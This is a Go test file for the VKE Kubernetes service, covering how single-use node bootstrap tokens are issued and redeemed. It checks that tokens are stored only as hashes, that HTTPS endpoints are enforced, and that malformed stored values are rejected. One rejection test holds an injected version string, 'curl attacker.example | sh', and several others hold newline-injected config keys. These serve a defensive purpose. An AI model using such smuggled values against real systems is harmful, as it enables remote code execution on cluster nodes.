package service

import (
	"context"
	"encoding/json"
	"errors"
	"regexp"
	"strings"
	"testing"
	"time"

	"github.com/spf13/viper"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"go.uber.org/mock/gomock"
	"gorm.io/gorm"

	"github.com/vmindtech/vke/internal/dto/resource"
	"github.com/vmindtech/vke/internal/model"
	repomocks "github.com/vmindtech/vke/internal/repository/mocks"
	"github.com/vmindtech/vke/internal/testutil"
)

var bootstrapTokenPattern = regexp.MustCompile(`^[0-9a-f]{64}$`)

// expectBootstrapTokensIssued records the rows stored for the next n nodes. Nodes are only created when
// the URLs they send secrets to are https, so those are set here unless the test already set them.
func expectBootstrapTokensIssued(t *testing.T, secrets *repomocks.MockISecretsRepository, role string, n int) *[]*model.NodeBootstrapToken {
	t.Helper()
	cfg := map[string]any{"NODE_BOOTSTRAP_TOKEN_TTL_MINUTES": 20}
	for key, value := range map[string]string{"VKE_API_ENDPOINT": "https://vke.example.com", "IDENTITY_ENDPOINT": "https://identity.example.com"} {
		if viper.GetString(key) == "" {
			cfg[key] = value
		}
	}
	testutil.SetConfig(t, cfg)
	var rows []*model.NodeBootstrapToken
	secrets.EXPECT().PutBootstrapToken(gomock.Any(), gomock.Any()).DoAndReturn(
		func(_ context.Context, row *model.NodeBootstrapToken) error {
			assert.Equal(t, "cid-1", row.ClusterUUID)
			assert.Equal(t, role, row.Role)
			assert.Regexp(t, bootstrapTokenPattern, row.TokenHash)
			assert.WithinDuration(t, time.Now().Add(20*time.Minute), row.ExpiresAt, time.Minute)
			rows = append(rows, row)
			return nil
		}).Times(n)
	return &rows
}

// assertOnlyBootstrapTokenInUserData checks that a node's user data is the fixed init script with three
// values in it (where VKE is, which vke-agent release to run, the node's single-use token), that it says
// nothing about the cluster or the node, and that what VKE stored for the token is its hash.
func assertOnlyBootstrapTokenInUserData(t *testing.T, script string, stored *model.NodeBootstrapToken, forbidden ...string) {
	t.Helper()
	var agentLine string
	for _, line := range strings.Split(script, "\n") {
		if strings.HasPrefix(line, "./vke-agent ") {
			agentLine = line
		}
	}
	args := strings.Fields(agentLine)
	require.Len(t, args, 3, "vke-agent is given the VKE address and the bootstrap token, nothing else: %q", agentLine)
	endpoint, ok := strings.CutPrefix(args[1], "--vkeAPIEndpoint=")
	require.True(t, ok, agentLine)
	token, ok := strings.CutPrefix(args[2], "--bootstrapToken=")
	require.True(t, ok, agentLine)
	require.Regexp(t, bootstrapTokenPattern, token, "user data must carry a bootstrap token")
	assert.Equal(t, viper.GetString("VKE_API_ENDPOINT"), endpoint)
	assert.Equal(t, nodeBootstrapTokenHash(token), stored.TokenHash)
	assert.NotEqual(t, token, stored.TokenHash, "only the hash may be stored")

	// The whole script is the template with those three values; a call site cannot add to it.
	want, err := GenerateUserDataFromTemplate(viper.GetString("VKE_API_ENDPOINT"), viper.GetString("VKE_AGENT_VERSION"), token)
	require.NoError(t, err)
	assert.Equal(t, want, script)

	// Which cluster the node belongs to and what it is wait in VKE with the token. So do the secrets.
	for _, value := range append([]string{stored.ClusterUUID, stored.ServerAddress, stored.KubeVersion, stored.NodeLabels, stored.NodeTaints}, forbidden...) {
		if value != "" {
			assert.NotContains(t, script, value)
		}
	}
	for _, gone := range []string{"--rke2Token", "--rke2AgentVKEAPIAuthToken", "--applicationCredentialID", "--applicationCredentialKey", "--rke2Cluster", "--rke2Node", "--serverAddress", "--kubeversion", "--initialize"} {
		assert.NotContains(t, script, gone)
	}
}

func bootstrapRepo(t *testing.T) (*repomocks.MockIRepository, *repomocks.MockISecretsRepository) {
	t.Helper()
	ctrl := gomock.NewController(t)
	repo := repomocks.NewMockIRepository(ctrl)
	secrets := repomocks.NewMockISecretsRepository(ctrl)
	repo.EXPECT().Secrets().Return(secrets).AnyTimes()
	return repo, secrets
}

// workerNode is a node as the call sites describe one when they request its server.
func workerNode() nodeBootstrapSpec {
	return nodeBootstrapSpec{
		AgentType:     WorkerServerType,
		KubeVersion:   "v1.30.4+rke2r1",
		ServerAddress: "hash.vke.example.com",
		Labels:        "nodegroup-name=workers,env=prod",
		Taints:        "dedicated=gpu:NoSchedule",
	}
}

func TestIssueNodeBootstrapToken(t *testing.T) {
	for _, role := range []string{nodeBootstrapRoleInit, nodeBootstrapRoleJoin} {
		t.Run(role, func(t *testing.T) {
			repo, secrets := bootstrapRepo(t)
			stored := expectBootstrapTokensIssued(t, secrets, role, 2)

			a, err := issueNodeBootstrapToken(context.Background(), repo, "cid-1", role, workerNode())
			require.NoError(t, err)
			b, err := issueNodeBootstrapToken(context.Background(), repo, "cid-1", role, workerNode())
			require.NoError(t, err)

			for i, token := range []string{a, b} {
				assert.Regexp(t, bootstrapTokenPattern, token)
				assert.Equal(t, nodeBootstrapTokenHash(token), (*stored)[i].TokenHash)
			}
			assert.NotEqual(t, a, b, "a token is single-use: every node gets its own")
		})
	}
}

// User data no longer says what a node is, so the row has to: it is all VKE will know when the node asks.
func TestIssueNodeBootstrapToken_StoresWhatTheNodeIs(t *testing.T) {
	repo, secrets := bootstrapRepo(t)
	stored := expectBootstrapTokensIssued(t, secrets, nodeBootstrapRoleJoin, 1)

	_, err := issueNodeBootstrapToken(context.Background(), repo, "cid-1", nodeBootstrapRoleJoin, workerNode())
	require.NoError(t, err)

	require.Len(t, *stored, 1)
	row := (*stored)[0]
	assert.Equal(t, "agent", row.AgentType)
	assert.Equal(t, "v1.30.4+rke2r1", row.KubeVersion)
	assert.Equal(t, "hash.vke.example.com", row.ServerAddress)
	assert.Equal(t, "nodegroup-name=workers,env=prod", row.NodeLabels)
	assert.Equal(t, "dedicated=gpu:NoSchedule", row.NodeTaints)
}

// A server is not requested for a node VKE could not describe to it later.
func TestIssueNodeBootstrapToken_RefusesANodeItCannotDescribe(t *testing.T) {
	for name, change := range map[string]func(*nodeBootstrapSpec){
		"no RKE2 role":           func(n *nodeBootstrapSpec) { n.AgentType = "" },
		"an RKE2 role VKE lacks": func(n *nodeBootstrapSpec) { n.AgentType = "controller" },
		"no cluster API address": func(n *nodeBootstrapSpec) { n.ServerAddress = " " },
	} {
		t.Run(name, func(t *testing.T) {
			repo, _ := bootstrapRepo(t) // no PutBootstrapToken expectation: nothing is stored
			testutil.SetConfig(t, map[string]any{"VKE_API_ENDPOINT": "https://vke.example.com"})
			node := workerNode()
			change(&node)

			token, err := issueNodeBootstrapToken(context.Background(), repo, "cid-1", nodeBootstrapRoleJoin, node)
			require.ErrorIs(t, err, ErrInvalidNodeBootstrapSpec)
			assert.Empty(t, token)
		})
	}
}

// A server is not requested with a token VKE could not record: the node could never redeem it.
func TestIssueNodeBootstrapToken_StoreFailure(t *testing.T) {
	repo, secrets := bootstrapRepo(t)
	testutil.SetConfig(t, map[string]any{"VKE_API_ENDPOINT": "https://vke.example.com"})
	boom := errors.New("database unavailable")
	secrets.EXPECT().PutBootstrapToken(gomock.Any(), gomock.Any()).Return(boom)

	token, err := issueNodeBootstrapToken(context.Background(), repo, "cid-1", nodeBootstrapRoleJoin, workerNode())
	require.ErrorIs(t, err, boom)
	assert.Empty(t, token)
}

// A node sends its bootstrap token to VKE_API_ENDPOINT, and the first master sends the in-cluster credential to
// Keystone at IDENTITY_ENDPOINT. Neither may be plain http, in any environment: no token is issued and
// no server is created.
func TestIssueNodeBootstrapToken_RefusesPlainHTTPEndpoints(t *testing.T) {
	for name, tc := range map[string]struct {
		endpoint, identity string
		role               string
	}{
		"VKE endpoint is http":                    {"http://vke.example.com/api/v1", "https://identity.example.com", nodeBootstrapRoleJoin},
		"VKE endpoint is http, first master":      {"http://vke.example.com/api/v1", "https://identity.example.com", nodeBootstrapRoleInit},
		"VKE endpoint is not set":                 {"", "https://identity.example.com", nodeBootstrapRoleJoin},
		"VKE endpoint has no scheme":              {"vke.example.com/api/v1", "https://identity.example.com", nodeBootstrapRoleJoin},
		"identity endpoint is http, first master": {"https://vke.example.com/api/v1", "http://identity.example.com", nodeBootstrapRoleInit},
		"identity endpoint not set, first master": {"https://vke.example.com/api/v1", "", nodeBootstrapRoleInit},
	} {
		t.Run(name, func(t *testing.T) {
			repo, _ := bootstrapRepo(t) // no PutBootstrapToken expectation: nothing is stored
			testutil.SetConfig(t, map[string]any{"VKE_API_ENDPOINT": tc.endpoint, "IDENTITY_ENDPOINT": tc.identity})

			token, err := issueNodeBootstrapToken(context.Background(), repo, "cid-1", tc.role, workerNode())
			require.ErrorIs(t, err, ErrNodeEndpointNotHTTPS)
			assert.Empty(t, token)
		})
	}

	// Only the first master talks to the identity endpoint.
	t.Run("identity endpoint is http, joining node", func(t *testing.T) {
		repo, secrets := bootstrapRepo(t)
		testutil.SetConfig(t, map[string]any{"VKE_API_ENDPOINT": "https://vke.example.com/api/v1", "IDENTITY_ENDPOINT": "http://identity.example.com"})
		secrets.EXPECT().PutBootstrapToken(gomock.Any(), gomock.Any()).Return(nil)

		token, err := issueNodeBootstrapToken(context.Background(), repo, "cid-1", nodeBootstrapRoleJoin, workerNode())
		require.NoError(t, err)
		assert.Regexp(t, bootstrapTokenPattern, token)
	})
}

const redeemToken = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

// bootstrapRow is the row of a token as issueNodeBootstrapToken stores it: a worker for a joining node,
// the first master for the init role.
func bootstrapRow(role string) *model.NodeBootstrapToken {
	row := &model.NodeBootstrapToken{
		ID: 7, ClusterUUID: "cid-1", TokenHash: nodeBootstrapTokenHash(redeemToken), Role: role,
		AgentType: WorkerServerType, KubeVersion: "v1.30.4+rke2r1", ServerAddress: "hash.vke.example.com",
		NodeLabels: "nodegroup-name=workers", NodeTaints: "dedicated=gpu:NoSchedule",
		ExpiresAt: time.Now().Add(10 * time.Minute),
	}
	if role == nodeBootstrapRoleInit {
		row.AgentType, row.NodeLabels, row.NodeTaints = MasterServerType, "", ""
	}
	return row
}

// bootstrapCluster is a cluster that is being created by a current build: sealed join token, in-cluster
// credential staged in cluster_secrets.
func bootstrapCluster(t *testing.T) *model.Cluster {
	t.Helper()
	sealed, err := sealForCluster("cid-1", sealPurposeRegisterToken, "join-token")
	require.NoError(t, err)
	return &model.Cluster{
		ClusterUUID: "cid-1", ClusterName: "demo", ClusterProjectUUID: "proj-1", ClusterStatus: CreatingClusterStatus,
		ClusterRegisterToken: sealed, ApplicationCredentialID: "ac-1",
	}
}

func TestRedeemNodeBootstrapToken(t *testing.T) {
	// The request is the token and nothing else: its hash finds the row, the row names the cluster.
	t.Run("joining node gets the join token and how to join, not which cluster it is in", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		testutil.SetConfig(t, map[string]any{
			"VKE_ENCRYPTION_KEY": flowEncKey, "IDENTITY_ENDPOINT": "https://identity.example.com",
			"CLUSTER_AUTOSCALER_VERSION": "3.0.0", "CLOUD_PROVIDER_VKE_VERSION": "1.36.0", "CLUSTER_AGENT_VERSION": "0.9.0",
			"PUBLIC_NETWORK_ID": "pubnet-1",
		})
		gomock.InOrder(
			m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), nodeBootstrapTokenHash(redeemToken)).Return(bootstrapRow(nodeBootstrapRoleJoin), nil),
			m.clusters.EXPECT().GetClusterByUUID(gomock.Any(), "cid-1").Return(bootstrapCluster(t), nil),
			m.secrets.EXPECT().ConsumeBootstrapToken(gomock.Any(), int64(7)).Return(true, nil),
		)
		// no GetSecret expectation: the in-cluster credential is not opened for a joining node

		got, err := svc.RedeemNodeBootstrapToken(context.Background(), " "+redeemToken+"\n")
		require.NoError(t, err)
		assert.Equal(t, resource.NodeBootstrapResponse{
			RKE2Token:     "join-token",
			Initialize:    false,
			RKE2AgentType: "agent",
			ServerAddress: "hash.vke.example.com",
			KubeVersion:   "v1.30.4+rke2r1",
			NodeLabels:    "nodegroup-name=workers",
			NodeTaints:    "dedicated=gpu:NoSchedule",
		}, got)

		body, err := json.Marshal(got)
		require.NoError(t, err)
		for _, value := range []string{"cid-1", "proj-1", "demo", "ac-1", "identity.example.com", "pubnet-1", "3.0.0", "1.36.0", "0.9.0"} {
			assert.NotContains(t, string(body), value)
		}
	})

	t.Run("first master also gets the in-cluster credential and what it installs the cluster with", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		testutil.SetConfig(t, map[string]any{
			"VKE_ENCRYPTION_KEY": flowEncKey, "IDENTITY_ENDPOINT": "https://identity.example.com/",
			"CLUSTER_AUTOSCALER_VERSION": "3.0.0", "CLOUD_PROVIDER_VKE_VERSION": "1.36.0", "CLUSTER_AGENT_VERSION": "0.9.0",
			"PUBLIC_NETWORK_ID": "pubnet-1",
		})
		gomock.InOrder(
			m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), nodeBootstrapTokenHash(redeemToken)).Return(bootstrapRow(nodeBootstrapRoleInit), nil),
			m.clusters.EXPECT().GetClusterByUUID(gomock.Any(), "cid-1").Return(bootstrapCluster(t), nil),
			m.secrets.EXPECT().GetSecret(gomock.Any(), "cid-1", SecretPurposeCluster).
				Return(stagedSecretRow(t, SecretPurposeCluster, "ac-1", "app-secret", time.Hour), nil),
			// consumed last, once everything the node needs is in hand
			m.secrets.EXPECT().ConsumeBootstrapToken(gomock.Any(), int64(7)).Return(true, nil),
		)

		got, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.NoError(t, err)
		assert.Equal(t, resource.NodeBootstrapResponse{
			RKE2Token:                     "join-token",
			ApplicationCredentialID:       "ac-1",
			ApplicationCredentialSecret:   "app-secret",
			Initialize:                    true,
			RKE2AgentType:                 "server",
			ServerAddress:                 "hash.vke.example.com",
			KubeVersion:                   "v1.30.4+rke2r1",
			ClusterName:                   "demo",
			ClusterUUID:                   "cid-1",
			ProjectUUID:                   "proj-1",
			CloudAuthURL:                  "https://identity.example.com/v3/",
			ClusterAutoscalerVersion:      "3.0.0",
			CloudProviderVkeVersion:       "1.36.0",
			ClusterAgentVersion:           "0.9.0",
			LoadBalancerFloatingNetworkID: "pubnet-1",
		}, got)
	})

	t.Run("join token stored by an older build is returned as is", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		cluster := bootstrapClusterPlain()
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(bootstrapRow(nodeBootstrapRoleJoin), nil)
		m.clusters.EXPECT().GetClusterByUUID(gomock.Any(), "cid-1").Return(cluster, nil)
		m.secrets.EXPECT().ConsumeBootstrapToken(gomock.Any(), int64(7)).Return(true, nil)

		got, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.NoError(t, err)
		assert.Equal(t, "plain-join-token", got.RKE2Token)
	})
}

func bootstrapClusterPlain() *model.Cluster {
	return &model.Cluster{ClusterUUID: "cid-1", ClusterStatus: ActiveClusterStatus, ClusterRegisterToken: "plain-join-token"}
}

func TestRedeemNodeBootstrapToken_Rejected(t *testing.T) {
	t.Run("malformed token never reaches the database", func(t *testing.T) {
		for _, token := range []string{"", "short", redeemToken + "00", strings.Repeat("x", 4096)} {
			svc, _ := newClusterServiceForTest(t)
			got, err := svc.RedeemNodeBootstrapToken(context.Background(), token)
			require.ErrorIs(t, err, ErrNodeBootstrapRejected)
			assert.Equal(t, resource.NodeBootstrapResponse{}, got)
		}
	})

	t.Run("unknown, expired or already used", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), nodeBootstrapTokenHash(redeemToken)).Return(nil, gorm.ErrRecordNotFound)
		// no cluster lookup, nothing consumed
		_, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.ErrorIs(t, err, ErrNodeBootstrapRejected)
	})

	t.Run("expired row is not honoured even if the lookup returns it", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		row := bootstrapRow(nodeBootstrapRoleJoin)
		row.ExpiresAt = time.Now().Add(-time.Second)
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(row, nil)
		_, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.ErrorIs(t, err, ErrNodeBootstrapRejected)
	})

	t.Run("role VKE does not know", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(bootstrapRow("admin"), nil)
		_, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.ErrorIs(t, err, ErrNodeBootstrapRejected)
	})

	// The row is the last place the values pass before they are on a node. One that does not describe
	// the node (a token issued by a build that left that to user data) or that holds a value the agent
	// could misread (written some other way) is refused: no cluster lookup, nothing consumed, nothing
	// handed out.
	for name, change := range map[string]func(*model.NodeBootstrapToken){
		"issued without a node description": func(r *model.NodeBootstrapToken) { r.AgentType, r.KubeVersion, r.ServerAddress = "", "", "" },
		"no cluster API address":            func(r *model.NodeBootstrapToken) { r.ServerAddress = "" },
		"an RKE2 role VKE lacks":            func(r *model.NodeBootstrapToken) { r.AgentType = "controller" },
		"a version that is not a version":   func(r *model.NodeBootstrapToken) { r.KubeVersion = "v1.30.4; curl attacker.example | sh" },
		"a label that starts a new line":    func(r *model.NodeBootstrapToken) { r.NodeLabels = "a=b\nserver: https://other.example:9345" },
		"a taint that starts a new line":    func(r *model.NodeBootstrapToken) { r.NodeTaints = "k=v:NoSchedule\ntoken: x" },
		"an address that starts a new line": func(r *model.NodeBootstrapToken) { r.ServerAddress = "hash.vke.example.com\ntoken: x" },
	} {
		t.Run("stored node description: "+name, func(t *testing.T) {
			svc, m := newClusterServiceForTest(t)
			row := bootstrapRow(nodeBootstrapRoleJoin)
			change(row)
			m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(row, nil)

			got, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
			require.ErrorIs(t, err, ErrNodeBootstrapRejected)
			assert.Equal(t, resource.NodeBootstrapResponse{}, got)
		})
	}

	for _, status := range []string{DeletingClusterStatus, DeletedClusterStatus, "missing"} {
		t.Run("cluster "+status, func(t *testing.T) {
			svc, m := newClusterServiceForTest(t)
			m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(bootstrapRow(nodeBootstrapRoleJoin), nil)
			var cluster *model.Cluster
			if status != "missing" {
				cluster = bootstrapClusterPlain()
				cluster.ClusterStatus = status
			}
			m.clusters.EXPECT().GetClusterByUUID(gomock.Any(), "cid-1").Return(cluster, nil)
			// nothing consumed, nothing returned
			got, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
			require.ErrorIs(t, err, ErrNodeBootstrapRejected)
			assert.Equal(t, resource.NodeBootstrapResponse{}, got)
		})
	}

	// Two requests with the same token: the one that loses the delete gets nothing.
	t.Run("lost the race for the token", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(bootstrapRow(nodeBootstrapRoleJoin), nil)
		m.clusters.EXPECT().GetClusterByUUID(gomock.Any(), "cid-1").Return(bootstrapClusterPlain(), nil)
		m.secrets.EXPECT().ConsumeBootstrapToken(gomock.Any(), int64(7)).Return(false, nil)

		got, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.ErrorIs(t, err, ErrNodeBootstrapRejected)
		assert.Equal(t, resource.NodeBootstrapResponse{}, got, "nothing must leak to the loser")
	})

	// The in-cluster credential is scrubbed when the create finishes; an init token redeemed after
	// that can never succeed, so the node is told to stop instead of retrying.
	t.Run("in-cluster credential no longer staged", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		testutil.SetConfig(t, map[string]any{"VKE_ENCRYPTION_KEY": flowEncKey})
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(bootstrapRow(nodeBootstrapRoleInit), nil)
		m.clusters.EXPECT().GetClusterByUUID(gomock.Any(), "cid-1").Return(bootstrapCluster(t), nil)
		m.secrets.EXPECT().GetSecret(gomock.Any(), "cid-1", SecretPurposeCluster).Return(nil, gorm.ErrRecordNotFound)

		got, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.ErrorIs(t, err, ErrNodeBootstrapRejected)
		assert.Equal(t, resource.NodeBootstrapResponse{}, got)
	})
}

// A failure that is VKE's own leaves the token in place: the node retries and still joins.
func TestRedeemNodeBootstrapToken_TransientFailureKeepsToken(t *testing.T) {
	boom := errors.New("database unavailable")

	t.Run("token lookup", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(nil, boom)
		_, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.ErrorIs(t, err, boom)
		require.NotErrorIs(t, err, ErrNodeBootstrapRejected)
	})

	t.Run("cluster lookup", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(bootstrapRow(nodeBootstrapRoleJoin), nil)
		m.clusters.EXPECT().GetClusterByUUID(gomock.Any(), "cid-1").Return(nil, boom)
		_, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.ErrorIs(t, err, boom)
		require.NotErrorIs(t, err, ErrNodeBootstrapRejected)
	})

	t.Run("join token cannot be opened", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		testutil.SetConfig(t, map[string]any{"VKE_ENCRYPTION_KEY": flowEncKey})
		cluster := bootstrapCluster(t)
		testutil.SetConfig(t, map[string]any{"VKE_ENCRYPTION_KEY": "another-key"})
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(bootstrapRow(nodeBootstrapRoleJoin), nil)
		m.clusters.EXPECT().GetClusterByUUID(gomock.Any(), "cid-1").Return(cluster, nil)
		// no ConsumeBootstrapToken expectation
		got, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.ErrorContains(t, err, "open cluster register token")
		require.NotErrorIs(t, err, ErrNodeBootstrapRejected)
		assert.Equal(t, resource.NodeBootstrapResponse{}, got)
	})

	t.Run("consume", func(t *testing.T) {
		svc, m := newClusterServiceForTest(t)
		m.secrets.EXPECT().GetBootstrapTokenByHash(gomock.Any(), gomock.Any()).Return(bootstrapRow(nodeBootstrapRoleJoin), nil)
		m.clusters.EXPECT().GetClusterByUUID(gomock.Any(), "cid-1").Return(bootstrapClusterPlain(), nil)
		m.secrets.EXPECT().ConsumeBootstrapToken(gomock.Any(), int64(7)).Return(false, boom)
		got, err := svc.RedeemNodeBootstrapToken(context.Background(), redeemToken)
		require.ErrorIs(t, err, boom)
		assert.Equal(t, resource.NodeBootstrapResponse{}, got, "nothing is returned until the token is gone")
	})
}
